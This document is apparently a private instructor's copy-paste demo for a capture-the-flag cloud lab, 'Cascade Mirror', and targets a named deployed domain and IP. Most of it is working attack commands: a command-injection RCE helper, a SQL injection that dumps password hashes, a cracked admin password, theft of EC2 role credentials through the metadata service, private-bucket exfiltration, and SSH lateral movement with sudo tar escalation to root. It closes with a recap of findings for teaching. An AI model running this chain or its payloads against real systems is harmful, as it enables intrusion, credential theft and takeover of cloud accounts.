# Cascade Mirror — live manual demo (copy-paste)

Run these against the **real deployed lab** (`cdnjs-mirror.net`) to show the full
chain by hand. Every block is paste-ready. For the hands-off version, just run
`bash exploit.sh`.

> ⚠️ Private file — real target + flags. Not for the public repo (it's git-ignored).
> Authorized classroom demo only.

**Target facts**

| | |
|---|---|
| Site | `https://cdnjs-mirror.net` (origin `13.61.153.243`) |
| Public bucket | `cascade-mirror-assets-321a` |
| Private bucket | `cascade-mirror-private-321a` |
| EC2 role | `cascade-mirror-web-role-321a` |
| Internal host | ci-worker container `172.17.0.2` |

---

## Setup — paste this first

```bash
B=https://cdnjs-mirror.net
JAR=/tmp/cm.jar

# run a command on the web box via the RCE, printing only the command's output
rce () { curl -sk -b "$JAR" --data-urlencode "host=127.0.0.1; $*" "$B/admin/upstream" \
  | python3 -c 'import sys,re,html
m=re.search(r"console-out\">(.*?)</pre>",sys.stdin.read(),re.S)
t=html.unescape(m.group(1)) if m else ""
print(t.split("rtt min/avg/max/mdev")[-1].split("ms",1)[-1].strip() if "rtt" in t else t.strip())'; }
```

---

## 1. Recon — the app leaks its own S3 bucket

```bash
# hidden paths
curl -sk "$B/robots.txt" | grep -i disallow

# the CSS/JS are served from S3 — read the homepage source and the bucket falls out
curl -sk "$B/" | grep -oE '[a-z0-9-]+\.s3\.[a-z0-9-]+\.amazonaws\.com' | sort -u
```

## 2. Cloud — the bucket is public & listable; pull the leaked source

```bash
# anonymous list — no credentials
aws s3 ls s3://cascade-mirror-assets-321a/ --recursive --no-sign-request

# a dev left an archive under a non-obvious prefix
aws s3 cp s3://cascade-mirror-assets-321a/internal/cascade-mirror-1.8.2-src.zip /tmp/src.zip --no-sign-request
unzip -o /tmp/src.zip -d /tmp/src && echo "--- hints ---" && cat /tmp/src/notes.md /tmp/src/routes_excerpt.py
```

The archive reveals: string-built SQL in `/search`, a `ping` ops tool using
`shell=True`, and that staff accounts are `first.last`.

## 3. SQL injection — dump the staff table

```bash
# UNION needs 5 columns; we surface username + role + the MD5 password hash
curl -sk -G "$B/search" --data-urlencode \
 "q=zzz%' UNION SELECT username,role,'staff','0',password_hash FROM staff-- -" \
 | grep -oE 'result-name[^>]*>[^<]+|[a-f0-9]{32}'
```

`j.okafor` (admin) → `4ca7c5c27c2314eecc71f67501abb724`.

```bash
# crack the unsalted MD5 (it's "letmein123")
echo -n letmein123 | md5sum        # == the hash above
```

## 4. Foothold — log in, then RCE via the "health check"

```bash
# authenticate as the admin we just cracked
curl -sk -c "$JAR" -d "username=j.okafor&password=letmein123" "$B/login" -o /dev/null

# /admin/upstream runs `ping -c1 <host>` with shell=True behind a weak validator.
# A payload that STARTS with a valid host passes, then ';' chains our command:
rce 'id'
rce 'cat /opt/cascade/user.txt'          # <-- USER FLAG
```

## 5. Cloud pivot — steal the instance-role credentials (IMDSv1)

```bash
ROLE=cascade-mirror-web-role-321a
rce "curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/$ROLE"
```

Copy the `AccessKeyId` / `SecretAccessKey` / `Token` from that JSON into your shell:

```bash
CREDS=$(rce "curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/$ROLE")
export AWS_ACCESS_KEY_ID=$(echo "$CREDS"     | python3 -c 'import sys,json;print(json.load(sys.stdin)["AccessKeyId"])')
export AWS_SECRET_ACCESS_KEY=$(echo "$CREDS" | python3 -c 'import sys,json;print(json.load(sys.stdin)["SecretAccessKey"])')
export AWS_SESSION_TOKEN=$(echo "$CREDS"     | python3 -c 'import sys,json;print(json.load(sys.stdin)["Token"])')
aws sts get-caller-identity          # proves we're now the EC2 role
```

## 6. Private bucket — read what the public never could

```bash
aws s3 ls s3://cascade-mirror-private-321a/ --recursive --region eu-north-1
aws s3 cp s3://cascade-mirror-private-321a/keys/ci-worker-deploy /tmp/ci-key --region eu-north-1
chmod 600 /tmp/ci-key
```

## 7. Lateral move + privesc → root

The internal container is reachable only *from the web box*, so drop the key onto
the foothold, SSH across, and abuse `sudo tar` (GTFOBins) for root:

```bash
KB64=$(base64 -w0 /tmp/ci-key)
rce "echo $KB64 | base64 -d > /tmp/.ck && chmod 600 /tmp/.ck && \
 ssh -i /tmp/.ck -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null deploy@172.17.0.2 \
 \"sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec='cat /root/root.txt'\"; \
 rm -f /tmp/.ck"
```

→ **ROOT FLAG** `TMLH{r00t_0n_ci_w0rker_privesc_complete}`.

*(Alternate privesc on the container: the root cron runs world-writable
`/opt/cascade/sync.sh` every minute — append a command and wait ~60s.)*

---

## Recap (what to say to the room)

| Finding | Where | Why it's bad |
|---|---|---|
| Public S3 list + leaked source | `cascade-mirror-assets-321a` | hands attackers config, usernames, the whole attack map |
| SQL injection | `/search` | full DB read incl. password hashes |
| Weak password + fast hash | `j.okafor` / MD5 | cracked in milliseconds |
| Command injection | `/admin/upstream` | RCE as the web user |
| IMDSv1, over-scoped role | EC2 metadata | web RCE → cloud credentials → private bucket |
| Lateral + privesc | ci-worker | reused key + `sudo tar` / world-writable cron → root |
